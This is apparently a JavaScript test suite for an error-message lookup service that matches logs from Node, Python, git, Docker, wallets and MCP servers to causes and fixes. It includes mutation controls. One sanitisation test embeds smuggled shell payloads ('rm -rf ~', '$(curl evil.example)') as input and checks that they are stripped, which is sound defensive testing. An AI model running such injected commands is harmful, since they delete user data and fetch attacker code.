// Mare Liberum · proof of the reef chart (node/reef.mjs, node/reefdoor.mjs, config/reef.json), since 3.250
//   chart    every entry has a cause, a way and a proof: a trial on a machine (its own error text fits its own pattern) or an official page
//   find     real messages of real tools, inside logs, with colours, in any place, find the right entry; ordinary text and other errors find none
//   safe     what a pattern caught comes into an answer without anything a shell would run
//   kept     no word of a message is written down: an id and a day, or a short hash of the bare form that is the same for two different places
//   doors    text, JSON, a page, the whole chart; think and /brain put the way off into their answer and look nothing up
// Negative controls at the end. No network. node tools/reef-proof.mjs [--no-controls]
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { proof, say, finish, noNetwork, nodeOf, ROOT } from './omega-kit.mjs';
let asked = 0; noNetwork((u) => { if (!/chatgpt-connectors/.test(u)) asked++; if (process.env.SAY) say(u); return null; }); const R = await import('../node/reef.mjs'), doc = JSON.parse(readFileSync(join(ROOT, 'config/reef.json'), 'utf8')), reef = R.createReef(doc);

say('the chart');
await proof('every entry has a cause, a way and a proof, and every error that was brought about finds its own entry', () => {
  assert.ok(reef.size >= 165, reef.size); assert.ok(reef.tried >= 82); assert.equal(new Set(reef.list.map((e) => e.id)).size, reef.size); let own = 0;
  for (const e of reef.list) { assert.ok(e.cause.length > 15 && e.ways.length && e.ways.every((w) => w.length > 5), e.id); assert.ok(e.tried?.on || /^https:\/\//.test(e.source || ''), `${e.id} has no proof`); assert.ok(!(e.tried && e.source), e.id); if (e.tried) { assert.ok(e.example, e.id); assert.ok(e.re.test(e.example), e.id); const h = reef.ask(e.example); if (h.hit.id === e.id) own++; else assert.ok(h.also.some((x) => x.id === e.id) || reef.find(e.example).some((x) => x.e.id === e.id), `${e.id} is lost behind ${h.hit.id}`); } }
  assert.ok(own / reef.tried >= 0.95, `${own} of ${reef.tried} come first`);
});

// (since 3.266) the page of an error is found by the words of the error: until 3.265 85 of 170 titles named only the cause
await proof('every page of an error names the error itself in its title and its heading, without a sign of the pattern', async () => {
  const D = await import('../node/reefdoor.mjs'); let own = 0; for (const e of reef.list) { const m = D.messageOf(e), h = D.reefEntryPage('https://mare.test', reef, e.id), t = /<title>([\s\S]*?)<\/title>/.exec(h)[1], h1 = /<h1>([\s\S]*?)<\/h1>/.exec(h)[1];
    assert.ok(m.length >= 8, `${e.id}: ${m}`); assert.doesNotMatch(m, e.example ? /^$/ : /\\|\(\?|\[\^|\|/, `${e.id}: ${m}`); assert.ok(e.example === m || !e.cause.startsWith(m), e.id); const first = m.slice(0, 20).replace(/[^\w ].*$/, '').trim(); if (first.length > 5) { assert.ok(t.includes(first), `${e.id}: ${t}`); assert.ok(h1.includes(first), e.id); } if (reef.ask(m)?.hit.id === e.id) own++; }
  assert.ok(own / reef.size >= 0.93, `${own} of ${reef.size} find their own entry`);
});
await proof('Jina Reader refusing a call without a key: the reason, a key first, our own reader second and named as ours by its address', () => {
  for (const t of ['{"data":null,"code":401,"name":"AuthenticationRequiredError","status":40103,"message":"You have been blocked from performing anonymous queries: suspicious activities were observed previously from your IP address. Please authenticate."}', 'AuthenticationRequiredError: You have been blocked from performing anonymous queries due to bad IP reputation.', 'GET https://r.jina.ai/https://example.com returned 401', 'https://s.jina.ai/?q=x 401 Unauthorized']) assert.equal(reef.ask(t)?.hit.id, 'jina-reader-401', t.slice(0, 50));
  const h = reef.get('jina-reader-401'); assert.match(h.ways[0], /^a free key from https:\/\/jina\.ai/); assert.match(h.ways[1], /mareliberum\.dev\/r\/.*leave the key header away.*scripts of a page are not run/); assert.match(h.not_this, /proxy/);
});

say('finding');
const REAL = [
  ['node-port-taken', "node:events:485\n      throw er; // Unhandled 'error' event\n      ^\n\nError: listen EADDRINUSE: address already in use :::3000\n    at Server.setupListenHandle [as _listen2] (node:net:1940:16)", '3000'],
  ['node-module-missing', "Error [ERR_MODULE_NOT_FOUND]: Cannot find package 'express' imported from /home/anna/geheim/app.js", 'npm install express'],
  ['npm-eresolve', '\u001b[31mnpm error\u001b[39m code ERESOLVE\nnpm error ERESOLVE unable to resolve dependency tree', null], ['py-no-module', 'Traceback (most recent call last):\n  File "/x/a.py", line 1, in <module>\n    import cv2\nModuleNotFoundError: No module named \'cv2\'', 'opencv-python'],
  ['git-rejected', " ! [rejected]        main -> main (fetch first)\nerror: failed to push some refs to 'https://example.com/x.git'", 'pull --rebase'], ['node-undefined-prop', "TypeError: Cannot read properties of undefined (reading 'map')", '.map'], ['mcp-accept', '{"jsonrpc":"2.0","error":{"code":-32000,"message":"Not Acceptable: Client must accept both application/json and text/event-stream"},"id":null}', 'text/event-stream'],
  ['ts-types-missing', "src/a.ts(1,16): error TS2307: Cannot find module 'fs' or its corresponding type declarations.", '@types/node'], ['pg-relation', 'ERROR:  relation "users" does not exist at character 15', 'users'], ['docker-exec-format', 'exec /usr/local/bin/entry.sh: exec format error', 'linux/amd64'], ['py-asyncio-running', 'RuntimeError: asyncio.run() cannot be called from a running event loop', 'await main()'], ['http-cors', "Access to fetch at 'https://api.example.com/' from origin 'http://localhost:3000' has been blocked by CORS policy: No 'Access-Control-Allow-Origin' header is present", 'on the server'],
];
await proof('messages as they stand in real logs find the right entry, with the name filled in', () => { for (const [id, text, w] of REAL) { const a = reef.ask(text); assert.equal(a?.hit.id, id, `${text.slice(0, 60)} → ${a?.hit.id}`); if (w) assert.ok(JSON.stringify(a.hit).includes(w), `${id}: ${w}`); } });
// (since 3.282) what agents that work and pay run into: a wallet without gas, a payment that was used, a page that asks whether a person is there, a board that is not reached
await proof('errors of a wallet, a payment, a browser, a limit, an MCP server find their own entry, each read at its source; the cause of a failed fetch goes before the fetch itself', () => {
  for (const [t, id] of [['insufficient funds for gas * price + value: balance 0, tx cost 21000000000000', 'evm-no-gas'], ['nonce too low: next nonce 14, tx nonce 13', 'evm-nonce-low'], ['ERC20: transfer amount exceeds balance', 'erc20-balance'], ['HTTP 402 Payment Required {"x402Version":2,"accepts":[{"scheme":"exact"}]}', 'http-402'], ['invalid_exact_evm_payload_signature', 'x402-signature'], ['query returned more than 10000 results', 'rpc-logs-range'], ['You have exceeded a secondary rate limit. Please wait a few minutes before you try again.', 'gh-secondary'], ['Error: page.click: Target page, context or browser has been closed', 'pw-closed'], ['MCP error -32001: Request timed out', 'mcp-timeout'], ['Error: spawn npx ENOENT', 'spawn-enoent'], ['TypeError: fetch failed', 'node-fetch-failed'], ['TypeError: fetch failed\n  [cause]: Error: getaddrinfo ENOTFOUND api.example.com', 'curl-resolve']]) { const h = reef.ask(t)?.hit; assert.equal(h?.id, id, t); assert.ok(h.source || h.tried, id); }
});
await proof('ordinary words and unknown errors find nothing; the longest explanation wins over the first line', () => {
  for (const t of ['what is the weather in Berlin', 'compare crm tools for a small bakery', 'Error: the frobnicator is jammed', 'write a unit test for my parser', '', 'x'.repeat(50_000)]) assert.equal(reef.ask(t), null, t.slice(0, 40)); assert.equal(R.looksBroken('best pizza in Rome'), false); assert.equal(R.looksBroken('error TS2307'), true); assert.equal(reef.ask(`${'line\n'.repeat(300)}fatal: not a git repository (or any of the parent directories): .git`).hit.id, 'git-no-repo');
});
await proof('nothing a shell would run comes out of a message', () => {
  const a = reef.ask("Error: Cannot find module 'x; rm -rf ~ $(id) `id` | sh'"); const s = JSON.stringify(a); assert.doesNotMatch(s, /[;`|$]\s*\(?(?:rm|id|sh)|\$\(/); const b = reef.ask("Error: Cannot find package 'a$(curl evil.example)b' imported from x"); assert.doesNotMatch(JSON.stringify(b), /\$\(/);
});
await proof('two places with the same error have the same bare form, and it holds nothing of either', () => {
  const a = R.bare("Error: ENOENT: no such file '/home/anna/geheim/plan.txt' at 14:03 job 8f3a9c1d22"), b = R.bare("Error: ENOENT: no such file '/srv/bob/x.csv' at 09:59 job 77aa01bcde"); assert.equal(a, b); assert.doesNotMatch(a, /anna|geheim|bob|plan|8f3a/); const c = R.bare('error: could not open /home/anna/geheim/plan.txt'), d = R.bare('error: could not open C:\\Users\\bob\\x.csv'); assert.equal(c, d); assert.doesNotMatch(c, /anna|geheim|plan/);
});

say('the node');
const N = await nodeOf();
await proof('text for a pipe, JSON for a program, a page for a person, the whole chart for whoever says nothing', async () => {
  const p = await N.ask('/reef', { method: 'POST', body: REAL[0][1], accept: '*/*', headers: { 'content-type': 'text/plain' } }); assert.equal(p.s, 200); assert.match(p.x, /3000/); assert.match(p.x, /Not this:/); assert.match(p.x, /Checked: /); assert.ok(p.x.length < 1000, p.x.length); assert.equal((await N.ask('/reef', { method: 'POST', body: { error: REAL[4][1] } })).j.hit.id, 'git-rejected');
  const j = await N.ask(`/reef?e=${encodeURIComponent(REAL[1][1])}`); assert.equal(j.j.hit.id, 'node-module-missing'); assert.equal((await N.ask('/reef?e=the+frobnicator+failed')).j.known, false); const all = (await N.ask('/reef.json')).j; assert.equal(all.entries.length, reef.size); assert.ok(all.entries.every((e) => new RegExp(e.match, 'i') && !e.re));
  const ua = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', h = await N.ask('/reef', { accept: 'text/html', ua }); assert.match(h.x, /<h1>The reef chart/); const e = await N.ask('/reef/git-rejected', { accept: 'text/html', ua }); assert.equal(e.s, 200); assert.match(e.x, /What only looks like it/); assert.equal((await N.ask('/reef/nope')).s, 404); assert.match((await N.ask('/sitemaps/reef.xml')).x, /reef\/git-rejected/);
  const kept = JSON.stringify(await N.cfg.kv.get(`reef:day:${new Date().toISOString().slice(0, 10)}`)) + JSON.stringify(await N.cfg.kv.get('reef:gaps')); assert.match(kept, /node-port-taken/); assert.doesNotMatch(kept, /express|anna|geheim|frobnicator|3000/);
});
await proof('think and the brain carry the way off, at once and without looking anything up; a task that is no error is as before', async () => {
  asked = 0; const t0 = Date.now(), r = await N.ask('/mcp', { method: 'POST', accept: 'application/json, text/event-stream', body: { jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'think', arguments: { task: "TypeError: Cannot read properties of undefined (reading 'map')" } } } }), s = JSON.parse(/^data: (.*)$/m.exec(r.x)?.[1] || r.x).result.structuredContent;
  assert.match(s.answer.at, /\/reef\/node-undefined-prop/); assert.equal(s.answer.stage, 'verified'); assert.match(s.answer.text, /await missing/); assert.equal(asked, 0, 'something was looked up'); assert.ok(Date.now() - t0 < 3000);
  const b = await N.ask(`/brain?q=${encodeURIComponent('fatal: refusing to merge unrelated histories')}&fmt=compact`); assert.equal(b.j.reef.hit.id, 'git-unrelated'); assert.equal((await N.ask('/brain?q=convert+a+pdf+to+markdown&fmt=compact')).j.reef, undefined);
});
// (since 3.262) as an agent shortens them in a question, without quotes and often without the word error
const SHORT = [['kubernetes CrashLoopBackOff meaning', 'k8s-crashloop', /logs <pod> --previous/], ['git@github.com: Permission denied (publickey).', 'git-publickey', /ssh-add/], ['bash: line 1: ./deploy.sh: Permission denied', 'sh-not-executable', /chmod \+x \.\/deploy\.sh/], ["ModuleNotFoundError: No module named 'pkg_resources'", 'py-pkg-resources', /setuptools<82/], ['No module named distutils', 'py-distutils', /3\.12/], ['sqlalchemy QueuePool limit of size 5 overflow 10 reached', 'sqlalchemy-pool', /pool_size/], ['java.lang.UnsupportedClassVersionError class file version 65.0', 'java-class-version', /65 is 21/], ['error: RPC failed; HTTP 413 curl 22 git push', 'git-413', /ssh/], ['nginx 413 request entity too large', 'nginx-413', /client_max_body_size/], ['django.db.utils.OperationalError: no such table', 'django-no-table', /migrate/],
  ["error TS2304: Cannot find name 'process'", 'ts-types-missing', /@types\/node/], ['psycopg2.errors.UndefinedTable: relation does not exist', 'pg-relation', /pg_tables/], ['permission denied while trying to connect to the Docker daemon socket', 'docker-daemon', /usermod/], ['window is not defined next js', 'js-window', /useEffect/], ['error[E0382]: borrow of moved value: `x`', 'rust-moved', /clone/], ['new row violates row-level security policy for table "notes"', 'pg-rls', /CREATE POLICY/], ['terraform Error acquiring the state lock', 'tf-lock', /force-unlock/]];
await proof('messages as agents shorten them find their entry, and the first answer carries the cause, the first way and the source that was read; a how-to is no error', async () => {
  for (const [q, id, w] of SHORT) { const a = reef.ask(q); assert.equal(a?.hit.id, id, `${q} → ${a?.hit.id}`); assert.match(JSON.stringify(a.hit), w, id); }
  const M = await nodeOf(), ask = async (q) => (await M.ask(`/brain?fmt=beside&q=${encodeURIComponent(q)}`)).j, k = await ask(SHORT[0][0]); assert.equal(k.stage, 'answered'); assert.match(k.answer, /^The container starts, ends.* First: kubectl logs <pod> --previous/); assert.match(k.source, /^https:\/\/kubernetes\.io\//); assert.match(k.text, /Source, read \d{4}-\d\d-\d\d: https/);
  const v = await ask('fatal: refusing to merge unrelated histories'); assert.equal(v.stage, 'verified'); assert.match(v.answer, /First: git pull/); assert.notEqual((await ask('openssl generate self signed certificate command')).name, 'the reef chart of Mare Liberum');
});
await finish('reef-proof.mjs', [
  ['the title names only the cause', 'node/reefdoor.mjs', 'name = messageOf(e), ld', 'name = e.example || show(e.cause), ld'],
  ['the caught name wins over the named one', 'node/reef.mjs', 'named(b) - named(a) || b.n - a.n ||', 'b.n - a.n ||'], ['only what says "error" is one', 'node/core.mjs', '(looksBroken(q) || (a.hit.sure && !', '(looksBroken(q) || (false && !'], ['a how-to is an error', 'node/core.mjs', '(a.hit.sure && !/', '(a.hit.sure && !/zzzz/i.test(q) || /'], ['the first answer names no way', 'node/core.mjs', "found: `${reefed.hit.cause} First: ${reefed.hit.ways[0]}`, ", ''],
  ['the first line wins, not the longest', 'node/reef.mjs', 'named(b) - named(a) || b.n - a.n || a.i - b.i', 'a.i - b.i || a.n - b.n'], ['what was caught comes out as it is', 'node/reef.mjs', "String(s ?? '').replace(SAFE, '').slice(0, 120)", "String(s ?? '')"],
  ['the message is written down', 'node/reef.mjs', "createHash('sha256').update(bare(l)).digest('hex').slice(0, 12)", 'l.slice(0, 200)'], ['the bare form keeps paths', 'node/reef.mjs', ".replace(/(?:[A-Za-z]:)?(?:[\\\\/][\\w.@~+-]+){2,}/g, '/')", ''],
  ['every task goes to the chart', 'node/core.mjs', "const a = reefBook().ask(q); if (!a || !(looksBroken(q) ||", "const a = reefBook().ask(q) || reefBook().ask('fatal: not a git repository'); if (!a || !(true ||"], ['think looks it up all the same', 'node/core.mjs', 'if (reefed) return Promise.resolve({ ticket', 'if (false) return Promise.resolve({ ticket'],
]);
